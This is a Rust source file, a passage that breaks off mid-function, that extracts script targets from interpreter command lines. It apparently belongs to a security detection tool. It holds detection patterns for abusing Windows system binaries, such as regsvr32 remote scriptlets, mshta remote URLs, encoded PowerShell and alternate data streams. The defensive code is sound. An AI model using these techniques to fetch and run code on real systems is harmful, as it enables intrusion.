//! Pure command-line script target extractors for every built-in processor (#92, #93, #98).
//!
//! Extractors are pure functions over the raw command line and tokenised
//! arguments: they perform no I/O or OS calls, making them deterministic and
//! fuzzable on every platform.

#![forbid(unsafe_code)]

use serde::{Deserialize, Serialize};

use crate::context::cmdline::{
    PowerShellEdition, canonicalize_powershell_param, normalize_dashes,
    powershell_param_takes_value, split_args, split_cmd_args, strip_cmd_obfuscation,
};

use super::processor::ArgExtractorKind;
use super::registry::ScriptTypeId;

/// Classification of an extracted script/content target (#92, #93, #98).
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TargetKind {
    /// Local or UNC file path (including alternate data streams).
    File,
    /// Remote HTTP(S), FTP, or JNLP URL.
    Url,
    /// Inline script code passed via command-line flag (`-Command`, `-EncodedCommand`, `-c`, `-e`).
    InlineCode,
    /// Protocol-handler script (`vbscript:...`, `javascript:...`, `about:...`, `script:...`).
    ProtocolScript,
    /// Named interpreter module (`python -m <module>`).
    Module,
    /// Directory entry on a classpath (`java -cp <dir>`).
    ClasspathDir,
    /// Canonical Control Panel applet name (`control.exe /name <canonical>`).
    CanonicalApplet,
    /// Response/argument file (`java @argfile`).
    ArgFile,
    /// Standard input execution (`powershell -`, `cscript` with no file, `python -`).
    Stdin,
}

/// One script or content target extracted from a processor command line (#92, #93, #98).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExtractedTarget {
    /// Raw argument or target value as written on the command line.
    pub raw: String,
    /// Lexically cleaned path (quotes, `\\?\` prefix, and trailing whitespace trimmed) when [`Self::kind`] is [`TargetKind::File`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub normalized_path: Option<String>,
    /// Target kind.
    pub kind: TargetKind,
    /// Inferred script type slug, when known.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub script_type_hint: Option<String>,
    /// Whether the target points to a remote URL or UNC network share (`\\server\share`).
    pub is_remote: bool,
    /// Whether the target names an NTFS alternate data stream (`file.txt:evil.vbs`).
    pub is_ads: bool,
    /// Explicit script engine override (for example `cscript //E:jscript`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub engine_override: Option<String>,
    /// Semantic action hint (for example `msi_uninstall`, `msi_admin_install`, `msi_advertise`, `hh_decompile`, `cmd_chained`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub action_hint: Option<String>,
}

impl ExtractedTarget {
    fn file(raw: &str, type_hint: Option<&str>) -> Self {
        let cleaned = clean_path(raw);
        let is_remote = is_unc_path(&cleaned) || is_remote_url(&cleaned);
        let is_ads = has_ads_stream(&cleaned);
        Self {
            raw: raw.to_owned(),
            normalized_path: Some(cleaned),
            kind: TargetKind::File,
            script_type_hint: type_hint.map(str::to_owned),
            is_remote,
            is_ads,
            engine_override: None,
            action_hint: None,
        }
    }

    fn url(raw: &str, type_hint: Option<&str>) -> Self {
        Self {
            raw: raw.to_owned(),
            normalized_path: None,
            kind: TargetKind::Url,
            script_type_hint: type_hint.map(str::to_owned),
            is_remote: true,
            is_ads: false,
            engine_override: None,
            action_hint: None,
        }
    }

    fn inline(raw: &str, type_hint: Option<&str>) -> Self {
        Self {
            raw: raw.to_owned(),
            normalized_path: None,
            kind: TargetKind::InlineCode,
            script_type_hint: type_hint.map(str::to_owned),
            is_remote: false,
            is_ads: false,
            engine_override: None,
            action_hint: None,
        }
    }

    fn protocol(raw: &str, type_hint: Option<&str>) -> Self {
        Self {
            raw: raw.to_owned(),
            normalized_path: None,
            kind: TargetKind::ProtocolScript,
            script_type_hint: type_hint.map(str::to_owned),
            is_remote: false,
            is_ads: false,
            engine_override: None,
            action_hint: None,
        }
    }

    fn stdin(type_hint: Option<&str>) -> Self {
        Self {
            raw: "-".to_owned(),
            normalized_path: None,
            kind: TargetKind::Stdin,
            script_type_hint: type_hint.map(str::to_owned),
            is_remote: false,
            is_ads: false,
            engine_override: None,
            action_hint: None,
        }
    }

    fn with_action(mut self, hint: impl Into<String>) -> Self {
        self.action_hint = Some(hint.into());
        self
    }

    fn with_engine(mut self, engine: Option<String>) -> Self {
        self.engine_override = engine;
        self
    }
}

/// Extracts all script / content targets for `kind` from `raw_cmdline`.
#[must_use]
pub fn extract_for_kind(kind: &ArgExtractorKind, raw_cmdline: &str) -> Vec<ExtractedTarget> {
    match kind {
        ArgExtractorKind::PowerShell => extract_powershell(raw_cmdline),
        ArgExtractorKind::Wsh => extract_wsh(raw_cmdline),
        ArgExtractorKind::Mshta => extract_mshta(raw_cmdline),
        ArgExtractorKind::Cmd => extract_cmd(raw_cmdline),
        ArgExtractorKind::Msiexec => extract_msiexec(raw_cmdline),
        ArgExtractorKind::Wusa => extract_wusa(raw_cmdline),
        ArgExtractorKind::Hh => extract_hh(raw_cmdline),
        ArgExtractorKind::Control => extract_control(raw_cmdline),
        ArgExtractorKind::Rundll32 => extract_rundll32(raw_cmdline),
        ArgExtractorKind::Regsvr32 => extract_regsvr32(raw_cmdline),
        ArgExtractorKind::Java => extract_java(raw_cmdline),
        ArgExtractorKind::Python => extract_python(raw_cmdline),
        ArgExtractorKind::Perl => extract_perl(raw_cmdline),
        ArgExtractorKind::Ruby => extract_ruby(raw_cmdline),
        ArgExtractorKind::Tcl => extract_tcl(raw_cmdline),
        ArgExtractorKind::Node => extract_node(raw_cmdline),
        ArgExtractorKind::Registry => extract_registry(raw_cmdline),
        ArgExtractorKind::Mmc => extract_mmc(raw_cmdline),
        ArgExtractorKind::PosixShell => extract_posix_shell(raw_cmdline),
        ArgExtractorKind::Generic {
            positional_index,
            inline_flags,
            value_flags,
        } => extract_generic(raw_cmdline, *positional_index, inline_flags, value_flags),
    }
}

/// Convenience helper dispatching by built-in processor slug or image name (#92).
#[must_use]
pub fn extract_for_processor(processor_or_image: &str, raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let base = processor_or_image
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(processor_or_image)
        .trim_matches('"')
        .to_ascii_lowercase();
    let stem = base.strip_suffix(".exe").unwrap_or(&base);
    if PowerShellEdition::from_image(processor_or_image).is_some() {
        return extract_for_kind(&ArgExtractorKind::PowerShell, raw_cmdline);
    }
    let kind = match stem {
        "powershell" | "powershell_ise" | "pwsh" => ArgExtractorKind::PowerShell,
        "wscript" | "cscript" => ArgExtractorKind::Wsh,
        "mshta" => ArgExtractorKind::Mshta,
        "cmd" => ArgExtractorKind::Cmd,
        "msiexec" => ArgExtractorKind::Msiexec,
        "wusa" => ArgExtractorKind::Wusa,
        "hh" => ArgExtractorKind::Hh,
        "control" => ArgExtractorKind::Control,
        "rundll32" => ArgExtractorKind::Rundll32,
        "regsvr32" => ArgExtractorKind::Regsvr32,
        "java" | "javaw" | "javaws" => ArgExtractorKind::Java,
        "python" | "pythonw" | "python3" | "py" | "pyw" => ArgExtractorKind::Python,
        s if s.starts_with("python3.") => ArgExtractorKind::Python,
        "perl" | "wperl" => ArgExtractorKind::Perl,
        "ruby" | "rubyw" => ArgExtractorKind::Ruby,
        "tclsh" | "wish" => ArgExtractorKind::Tcl,
        "node" => ArgExtractorKind::Node,
        "regedit" | "reg" | "regini" => ArgExtractorKind::Registry,
        "mmc" => ArgExtractorKind::Mmc,
        "bash" | "sh" | "zsh" | "dash" | "ksh" | "posix_shell" => ArgExtractorKind::PosixShell,
        _ => return Vec::new(),
    };
    extract_for_kind(&kind, raw_cmdline)
}

/// Parses a Unix-style `#!` shebang line from script file bytes (#92).
/// Returns `(interpreter_path, optional_arg)` if the buffer starts with `#!`.
#[must_use]
pub fn parse_unix_shebang(content: &[u8]) -> Option<(String, Option<String>)> {
    let rest = content.strip_prefix(b"#!")?;
    let line_end = rest.iter().position(|&b| b == b'\n').unwrap_or(rest.len());
    let line = std::str::from_utf8(&rest[..line_end.min(512)]).ok()?;
    let trimmed = line.trim();
    if trimmed.is_empty() {
        return None;
    }
    let mut parts = trimmed.split_whitespace();
    let interp = parts.next()?.to_owned();
    let arg = parts.next().map(str::to_owned);
    Some((interp, arg))
}

fn extract_powershell(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let edition = args
        .first()
        .and_then(|a| PowerShellEdition::from_image(a))
        .unwrap_or(PowerShellEdition::WindowsPowerShell51);
    let mut out = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);
        if norm == "-" {
            out.push(ExtractedTarget::stdin(Some(ScriptTypeId::POWERSHELL)));
            break;
        }
        if let Some(canon) = canonicalize_powershell_param(&norm, edition) {
            let inline_val = norm
                .strip_prefix("--")
                .or_else(|| norm.strip_prefix('-'))
                .or_else(|| norm.strip_prefix('/'))
                .and_then(|s| s.split_once([':', '=']).map(|(_, v)| v.to_owned()));
            match canon {
                "File" => {
                    let target = inline_val.or_else(|| {
                        i += 1;
                        args.get(i).cloned()
                    });
                    if let Some(path) = target {
                        if path == "-" {
                            out.push(ExtractedTarget::stdin(Some(ScriptTypeId::POWERSHELL)));
                        } else {
                            out.push(ExtractedTarget::file(&path, Some(ScriptTypeId::POWERSHELL)));
                        }
                    }
                    break;
                }
                "Command" => {
                    let cmd = inline_val.unwrap_or_else(|| args[i + 1..].join(" "));
                    if cmd.trim() == "-" {
                        out.push(ExtractedTarget::stdin(Some(ScriptTypeId::POWERSHELL)));
                    } else if !cmd.is_empty() {
                        out.push(ExtractedTarget::inline(
                            &cmd,
                            Some(ScriptTypeId::POWERSHELL),
                        ));
                    }
                    break;
                }
                "EncodedCommand" => {
                    let b64 = inline_val.or_else(|| {
                        i += 1;
                        args.get(i).cloned()
                    });
                    if let Some(payload) = b64 {
                        out.push(
                            ExtractedTarget::inline(&payload, Some(ScriptTypeId::POWERSHELL))
                                .with_action("encoded_command"),
                        );
                    }
                    break;
                }
                other => {
                    if inline_val.is_none() && powershell_param_takes_value(other) {
                        i += 1;
                    }
                }
            }
        } else if !norm.starts_with('-') && (!norm.starts_with('/') || norm[1..].contains('/')) {
            // Positional script path or command.
            if looks_like_script_ext(tok, &["ps1", "psm1", "psd1", "ps1xml", "psc1", "cdxml"])
                || tok.contains('\\')
                || tok.contains('/')
            {
                out.push(ExtractedTarget::file(tok, Some(ScriptTypeId::POWERSHELL)));
            } else {
                out.push(ExtractedTarget::inline(
                    &args[i..].join(" "),
                    Some(ScriptTypeId::POWERSHELL),
                ));
            }
            break;
        }
        i += 1;
    }
    out
}

fn extract_wsh(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut engine_override: Option<String> = None;
    let mut found_file = false;
    let mut out = Vec::new();

    for tok in args.iter().skip(1) {
        let norm = normalize_dashes(tok);
        if let Some(opt) = norm.strip_prefix("//") {
            let lower = opt.to_ascii_lowercase();
            if let Some(eng) = lower.strip_prefix("e:") {
                engine_override = Some(eng.to_owned());
            }
            // All other WSH host flags (//B //D //H: //I //Job: //Logo //NoLogo //S //T: //X //U)
            continue;
        }
        if !found_file {
            found_file = true;
            let inferred = infer_wsh_type(tok, engine_override.as_deref());
            let mut target =
                ExtractedTarget::file(tok, Some(inferred)).with_engine(engine_override.clone());
            if let Some(ref eng) = engine_override
                && !wsh_extension_matches_engine(tok, eng)
            {
                target = target.with_action("wsh_engine_override_mismatch");
            }
            out.push(target);
            break;
        }
    }
    if !found_file && !args.is_empty() && !args[0].is_empty() {
        // Interactive cscript/wscript with no script (stdin / no target).
        out.push(ExtractedTarget::stdin(Some(ScriptTypeId::VBSCRIPT)).with_engine(engine_override));
    }
    out
}

fn infer_wsh_type(path: &str, engine: Option<&str>) -> &'static str {
    match file_extension(path).as_deref() {
        Some("vbs" | "vbe") => ScriptTypeId::VBSCRIPT,
        Some("js" | "jse") => ScriptTypeId::JSCRIPT,
        Some("wsf" | "wsh") => ScriptTypeId::WSF,
        Some("wsc" | "sct") => ScriptTypeId::WINDOWS_SCRIPT_COMPONENT,
        _ => match engine {
            Some(e) if e.contains("jscript") => ScriptTypeId::JSCRIPT,
            _ => ScriptTypeId::VBSCRIPT,
        },
    }
}

fn wsh_extension_matches_engine(path: &str, engine: &str) -> bool {
    let ext = file_extension(path).unwrap_or_default();
    let e = engine.to_ascii_lowercase();
    if e.contains("vbscript") {
        matches!(ext.as_str(), "vbs" | "vbe")
    } else if e.contains("jscript") {
        matches!(ext.as_str(), "js" | "jse")
    } else {
        false
    }
}

fn extract_mshta(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    for tok in args.iter().skip(1) {
        let lower = tok.to_ascii_lowercase();
        if lower.starts_with("vbscript:")
            || lower.starts_with("javascript:")
            || lower.starts_with("about:")
        {
            out.push(
                ExtractedTarget::protocol(tok, Some(ScriptTypeId::HTML_APPLICATION))
                    .with_action("mshta_inline_protocol"),
            );
            break;
        }
        if is_remote_url(tok) {
            out.push(
                ExtractedTarget::url(tok, Some(ScriptTypeId::HTML_APPLICATION))
                    .with_action("mshta_remote_url"),
            );
            break;
        }
        if !tok.is_empty() {
            out.push(ExtractedTarget::file(
                tok,
                Some(ScriptTypeId::HTML_APPLICATION),
            ));
            break;
        }
    }
    out
}

fn extract_cmd(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let deobf = strip_cmd_obfuscation(raw_cmdline);
    let args = split_cmd_args(raw_cmdline);
    let has_chaining = has_cmd_chaining(&deobf);

    let mut out = Vec::new();
    let mut i = 1usize;
    let mut saw_exec_flag = false;
    while i < args.len() {
        let tok = &args[i];
        let lower = tok.to_ascii_lowercase();
        if !saw_exec_flag {
            if matches!(lower.as_str(), "/c" | "/k" | "/r") {
                saw_exec_flag = true;
                i += 1;
                continue;
            }
            if lower.starts_with('/') {
                i += 1;
                continue;
            }
        }
        // Handle `call <batch>` or `start [title] [/b|/min|/wait] <batch>`
        if lower == "call" {
            if let Some(next) = args.get(i + 1)
                && let Some(t) = batch_target_if_matching(next, has_chaining)
            {
                out.push(t);
            }
            i += 2;
            continue;
        }
        if lower == "start" {
            let mut j = i + 1;
            while j < args.len() {
                let candidate = &args[j];
                if candidate.starts_with('/') || candidate.is_empty() {
                    j += 1;
                    continue;
                }
                if let Some(t) = batch_target_if_matching(candidate, has_chaining) {
                    out.push(t);
                    break;
                }
                j += 1;
            }
            i = j + 1;
            continue;
        }
        // Check segments separated by `&`, `&&`, `||`, `|`.
        for segment in tok.split(['&', '|']) {
            let seg = segment.trim().trim_matches('"');
            if let Some(t) = batch_target_if_matching(seg, has_chaining) {
                out.push(t);
            }
        }
        i += 1;
    }
    out
}

fn batch_target_if_matching(token: &str, has_chaining: bool) -> Option<ExtractedTarget> {
    let ext = file_extension(token)?;
    let kind = match ext.as_str() {
        "bat" => ScriptTypeId::BATCH,
        "cmd" => ScriptTypeId::COMMAND,
        _ => return None,
    };
    let mut target = ExtractedTarget::file(token, Some(kind));
    if has_chaining {
        target = target.with_action("cmd_chained");
    }
    Some(target)
}

fn has_cmd_chaining(s: &str) -> bool {
    let mut in_quotes = false;
    for c in s.chars() {
        match c {
            '"' => in_quotes = !in_quotes,
            '&' | '|' | '>' | '<' if !in_quotes => return true,
            _ => {}
        }
    }
    false
}

fn extract_msiexec(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);
        let lower = norm.to_ascii_lowercase();

        // Check property assignments: TRANSFORMS=a.mst;b.mst and PATCH=p.msp
        if let Some((prop, val)) = tok.split_once('=') {
            if prop.eq_ignore_ascii_case("TRANSFORMS") {
                for mst in val.split(';').map(str::trim).filter(|s| !s.is_empty()) {
                    let mst_clean = mst.trim_matches('"');
                    if is_remote_url(mst_clean) {
                        out.push(
                            ExtractedTarget::url(mst_clean, Some(ScriptTypeId::WINDOWS_INSTALLER))
                                .with_action("msi_transform"),
                        );
                    } else {
                        out.push(
                            ExtractedTarget::file(mst_clean, Some(ScriptTypeId::WINDOWS_INSTALLER))
                                .with_action("msi_transform"),
                        );
                    }
                }
                i += 1;
                continue;
            }
            if prop.eq_ignore_ascii_case("PATCH") {
                for msp in val.split(';').map(str::trim).filter(|s| !s.is_empty()) {
                    let msp_clean = msp.trim_matches('"');
                    if is_remote_url(msp_clean) {
                        out.push(
                            ExtractedTarget::url(msp_clean, Some(ScriptTypeId::WINDOWS_INSTALLER))
                                .with_action("msi_patch"),
                        );
                    } else {
                        out.push(
                            ExtractedTarget::file(msp_clean, Some(ScriptTypeId::WINDOWS_INSTALLER))
                                .with_action("msi_patch"),
                        );
                    }
                }
                i += 1;
                continue;
            }
        }

        let flag = lower
            .strip_prefix('/')
            .or_else(|| lower.strip_prefix('-'))
            .unwrap_or("");
        let action_hint: Option<&str> = match flag {
            "i" | "package" => Some("msi_install"),
            "a" => Some("msi_admin_install"),
            "j" | "jm" | "ju" => Some("msi_advertise"),
            "p" | "update" => Some("msi_patch"),
            "x" | "uninstall" => Some("msi_uninstall"),
            _ => None,
        };
        if let Some(action) = action_hint
            && let Some(pkg) = args.get(i + 1)
        {
            push_msi_target(&mut out, pkg, action);
            i += 2;
            continue;
        }
        // Space-less attached form (e.g. `/ihttp://...`, `/i"C:\a.msi"`, `-i...`, `\u{2013}i...`).
        if let Some((action, attached)) = extract_msiexec_attached(&norm) {
            push_msi_target(&mut out, attached, action);
            i += 1;
            continue;
        }
        i += 1;
    }
    out
}

fn push_msi_target(out: &mut Vec<ExtractedTarget>, raw_pkg: &str, action: &str) {
    let pkg = raw_pkg.trim().trim_matches('"');
    if pkg.is_empty() {
        return;
    }
    let target = if is_remote_url(pkg) {
        ExtractedTarget::url(pkg, Some(ScriptTypeId::WINDOWS_INSTALLER)).with_action(action)
    } else {
        ExtractedTarget::file(pkg, Some(ScriptTypeId::WINDOWS_INSTALLER)).with_action(action)
    };
    out.push(target);
}

fn extract_msiexec_attached(norm: &str) -> Option<(&'static str, &str)> {
    let rest = norm.strip_prefix('/').or_else(|| norm.strip_prefix('-'))?;
    if rest.len() < 2 {
        return None;
    }
    let rest_lower = rest.to_ascii_lowercase();
    // `/i` has no other `msiexec` switches sharing the `i` prefix, so any
    // non-empty attached suffix is the package URL/path.
    if rest_lower.starts_with('i') {
        let pkg = rest[1..].trim_matches('"');
        return (!pkg.is_empty()).then_some(("msi_install", pkg));
    }
    // For `/jm`, `/ju`, `/a`, `/j`, `/p`, `/x`, avoid false positives on
    // switches such as `/passive` or `/promptrestart` by requiring the attached
    // suffix to look like a URL, path, package file, or product GUID.
    let (prefix_len, action) = if rest_lower.starts_with("jm") || rest_lower.starts_with("ju") {
        (2, "msi_advertise")
    } else if rest_lower.starts_with('a') {
        (1, "msi_admin_install")
    } else if rest_lower.starts_with('j') {
        (1, "msi_advertise")
    } else if rest_lower.starts_with('p') {
        (1, "msi_patch")
    } else if rest_lower.starts_with('x') {
        (1, "msi_uninstall")
    } else {
        return None;
    };
    let pkg = rest.get(prefix_len..)?.trim_matches('"');
    if pkg.is_empty() {
        return None;
    }
    if is_remote_url(pkg)
        || is_unc_path(pkg)
        || pkg.contains('\\')
        || pkg.contains('/')
        || looks_like_script_ext(pkg, &["msi", "msp"])
        || pkg.starts_with('{')
    {
        Some((action, pkg))
    } else {
        None
    }
}

fn extract_wusa(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    for tok in args.iter().skip(1) {
        let norm = normalize_dashes(tok);
        if norm.starts_with('/') || norm.starts_with('-') {
            continue;
        }
        if looks_like_script_ext(tok, &["msu"]) || tok.contains('\\') {
            out.push(ExtractedTarget::file(tok, Some(ScriptTypeId::MSU)));
            break;
        }
    }
    out
}

fn extract_hh(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    let mut decompile = false;
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);
        if norm.eq_ignore_ascii_case("-decompile") || norm.eq_ignore_ascii_case("/decompile") {
            decompile = true;
            // `hh.exe -decompile <out_dir> <file.chm>` — skip `<out_dir>`.
            i += 2;
            continue;
        }
        if let Some(chm_path) = extract_its_chm_path(tok) {
            let mut t = ExtractedTarget::file(chm_path, Some(ScriptTypeId::COMPILED_HTML));
            if decompile {
                t = t.with_action("hh_decompile");
            }
            out.push(t);
            break;
        }
        if !norm.starts_with('-') && !norm.starts_with('/') {
            let mut t = ExtractedTarget::file(tok, Some(ScriptTypeId::COMPILED_HTML));
            if decompile {
                t = t.with_action("hh_decompile");
            }
            out.push(t);
            break;
        }
        i += 1;
    }
    out
}

fn extract_its_chm_path(tok: &str) -> Option<&str> {
    let lower = tok.to_ascii_lowercase();
    let prefix_len = if lower.starts_with("mk:@msitstore:") {
        "mk:@msitstore:".len()
    } else if lower.starts_with("ms-its:") {
        "ms-its:".len()
    } else if lower.starts_with("its:") {
        "its:".len()
    } else {
        return None;
    };
    let rest = &tok[prefix_len..];
    Some(rest.split("::").next().unwrap_or(rest))
}

fn extract_control(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);
        if norm.eq_ignore_ascii_case("/name") || norm.eq_ignore_ascii_case("-name") {
            if let Some(canonical) = args.get(i + 1) {
                out.push(ExtractedTarget {
                    raw: canonical.clone(),
                    normalized_path: None,
                    kind: TargetKind::CanonicalApplet,
                    script_type_hint: Some(ScriptTypeId::CONTROL_PANEL_APPLET.to_owned()),
                    is_remote: false,
                    is_ads: false,
                    engine_override: None,
                    action_hint: Some("control_canonical_name".to_owned()),
                });
            }
            break;
        }
        if norm.starts_with('/') || norm.starts_with('-') {
            i += 1;
            continue;
        }
        // `control.exe foo.cpl,@0,2` -> strip `,@n,tab`
        let cpl_path = tok.split(',').next().unwrap_or(tok);
        out.push(ExtractedTarget::file(
            cpl_path,
            Some(ScriptTypeId::CONTROL_PANEL_APPLET),
        ));
        break;
    }
    out
}

fn extract_rundll32(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    let Some(first) = args.get(1) else {
        return out;
    };
    let lower_first = first.to_ascii_lowercase();
    if lower_first.starts_with("javascript:") || lower_first.starts_with("vbscript:") {
        out.push(
            ExtractedTarget::protocol(&args[1..].join(" "), Some(ScriptTypeId::HTML_APPLICATION))
                .with_action("rundll32_script_protocol"),
        );
        return out;
    }

    let (dll_part, entry_lower, rest_start) = parse_rundll32_entry(&args);

    // `rundll32 shell32.dll,Control_RunDLL <file>.cpl[,...]` (including comma+space variants)
    if entry_lower.starts_with("control_rundll") {
        if let Some(cpl_arg) = args.get(rest_start) {
            let cpl_path = cpl_arg.split(',').next().unwrap_or(cpl_arg);
            out.push(ExtractedTarget::file(
                cpl_path,
                Some(ScriptTypeId::CONTROL_PANEL_APPLET),
            ));
        }
        return out;
    }

    // `rundll32 mshtml.dll,RunHTMLApplication ...` (including comma+space variants)
    if entry_lower.starts_with("runhtmlapplication") {
        let rest = args.get(rest_start..).unwrap_or_default().join(" ");
        if !rest.is_empty() {
            out.push(
                ExtractedTarget::protocol(&rest, Some(ScriptTypeId::HTML_APPLICATION))
                    .with_action("rundll32_run_hta"),
            );
        }
        return out;
    }

    // `rundll32 setupapi.dll,InstallHinfSection DefaultInstall 132 <file>.inf`
    if entry_lower.starts_with("installhinfsection") || entry_lower.starts_with("launchinfsection")
    {
        if let Some(inf) = args
            .get(rest_start..)
            .unwrap_or_default()
            .iter()
            .find(|a| looks_like_script_ext(a, &["inf"]))
        {
            out.push(ExtractedTarget::file(inf, Some(ScriptTypeId::INF)));
        }
        return out;
    }

    // `rundll32 <file>.cpl,CPlApplet`
    if looks_like_script_ext(dll_part, &["cpl"]) {
        out.push(ExtractedTarget::file(
            dll_part,
            Some(ScriptTypeId::CONTROL_PANEL_APPLET),
        ));
    }
    out
}

/// Parses `rundll32 <dll>[,| ]<entry> [rest...]` across `dll,Entry`,
/// `dll, Entry`, `dll , Entry`, `dll ,Entry`, `dll Entry`, and quoted
/// `"dll, Entry"` forms, returning `(dll, entry_lowercase, rest_start_idx)`.
fn parse_rundll32_entry(args: &[String]) -> (&str, String, usize) {
    let first = &args[1];
    if let Some((dll, after_comma)) = first.split_once(',') {
        let inline_entry = after_comma.trim().trim_start_matches(',').trim();
        if !inline_entry.is_empty() {
            return (dll.trim(), inline_entry.to_ascii_lowercase(), 2);
        }
        let mut idx = 2usize;
        while args
            .get(idx)
            .is_some_and(|a| a.trim().chars().all(|c| c == ','))
        {
            idx += 1;
        }
        let entry = args
            .get(idx)
            .map(|a| a.trim().trim_start_matches(',').trim().to_ascii_lowercase())
            .unwrap_or_default();
        return (dll.trim(), entry, idx.saturating_add(1));
    }
    let mut idx = 2usize;
    while args
        .get(idx)
        .is_some_and(|a| a.trim().chars().all(|c| c == ','))
    {
        idx += 1;
    }
    let entry = args
        .get(idx)
        .map(|a| a.trim().trim_start_matches(',').trim().to_ascii_lowercase())
        .unwrap_or_default();
    (first.trim(), entry, idx.saturating_add(1))
}

fn extract_regsvr32(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    for tok in args.iter().skip(1) {
        let norm = normalize_dashes(tok);
        let lower = norm.to_ascii_lowercase();
        if let Some(val) = lower
            .strip_prefix("/i:")
            .or_else(|| lower.strip_prefix("-i:"))
        {
            // Slice the dash-normalized token (not raw `tok`) so multi-byte
            // Unicode dashes such as `\u{2013}` do not shift the prefix offset.
            let orig_val = norm[3..].trim_matches('"');
            if !val.is_empty() && !orig_val.is_empty() {
                if is_remote_url(orig_val) {
                    out.push(
                        ExtractedTarget::url(
                            orig_val,
                            Some(ScriptTypeId::WINDOWS_SCRIPT_COMPONENT),
                        )
                        .with_action("regsvr32_remote_scriptlet"),
                    );
                } else {
                    out.push(
                        ExtractedTarget::file(
                            orig_val,
                            Some(ScriptTypeId::WINDOWS_SCRIPT_COMPONENT),
                        )
                        .with_action("regsvr32_scriptlet"),
                    );
                }
            }
        }
    }
    out
}

fn extract_java(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let is_javaws = args.first().is_some_and(|a| {
        let low = a.to_ascii_lowercase();
        low.ends_with("javaws.exe") || low.ends_with("javaws")
    });
    let mut out = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);

        if let Some(argfile) = tok.strip_prefix('@')
            && !argfile.is_empty()
        {
            out.push(ExtractedTarget {
                raw: tok.clone(),
                normalized_path: Some(clean_path(argfile)),
                kind: TargetKind::ArgFile,
                script_type_hint: Some(ScriptTypeId::JAVA_ARCHIVE.to_owned()),
                is_remote: is_unc_path(argfile),
                is_ads: has_ads_stream(argfile),
                engine_override: None,
                action_hint: Some("java_argfile".to_owned()),
            });
            i += 1;
            continue;
        }

        if norm == "-jar" {
            if let Some(jar) = args.get(i + 1) {
                out.push(ExtractedTarget::file(jar, Some(ScriptTypeId::JAVA_ARCHIVE)));
            }
            break;
        }

        if matches!(norm.as_str(), "-cp" | "-classpath" | "--class-path") {
            if let Some(cp_list) = args.get(i + 1) {
                extract_classpath_entries(cp_list, &mut out);
                i += 2;
                continue;
            }
        } else if let Some(cp_list) = norm.strip_prefix("--class-path=") {
            extract_classpath_entries(cp_list, &mut out);
            i += 1;
            continue;
        }

        if norm.starts_with('-') {
            // Skip known two-token JVM options like `-p <path>`, `--module-path <path>`.
            if matches!(norm.as_str(), "-p" | "--module-path" | "-m" | "--module") {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }

        if is_javaws {
            if is_remote_url(tok) {
                out.push(
                    ExtractedTarget::url(tok, Some(ScriptTypeId::JAVA_ARCHIVE))
                        .with_action("javaws_remote_jnlp"),
                );
            } else {
                out.push(
                    ExtractedTarget::file(tok, Some(ScriptTypeId::JAVA_ARCHIVE))
                        .with_action("javaws_jnlp"),
                );
            }
            break;
        }

        // Single-file source launch (JDK 11+): `java Foo.java`
        if looks_like_script_ext(tok, &["java", "jar", "class"]) {
            out.push(ExtractedTarget::file(tok, Some(ScriptTypeId::JAVA_ARCHIVE)));
            break;
        }
        // Main class name — stop scanning JVM options.
        break;
    }
    out
}

fn extract_classpath_entries(cp_list: &str, out: &mut Vec<ExtractedTarget>) {
    // Windows classpath separator is `;` (and on Unix `:` when no drive letter).
    let sep = if cp_list.contains(';') || cp_list.contains('\\') {
        ';'
    } else {
        ':'
    };
    for entry in cp_list.split(sep).map(str::trim).filter(|s| !s.is_empty()) {
        if looks_like_script_ext(entry, &["jar", "zip", "class"]) {
            out.push(ExtractedTarget::file(
                entry,
                Some(ScriptTypeId::JAVA_ARCHIVE),
            ));
        } else {
            out.push(ExtractedTarget {
                raw: entry.to_owned(),
                normalized_path: Some(clean_path(entry)),
                kind: TargetKind::ClasspathDir,
                script_type_hint: Some(ScriptTypeId::JAVA_ARCHIVE.to_owned()),
                is_remote: is_unc_path(entry),
                is_ads: false,
                engine_override: None,
                action_hint: Some("java_classpath_dir".to_owned()),
            });
        }
    }
}

fn extract_python(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);
        if norm == "-" {
            out.push(ExtractedTarget::stdin(Some(ScriptTypeId::PYTHON)));
            break;
        }
        if norm == "-c" {
            if let Some(code) = args.get(i + 1) {
                out.push(
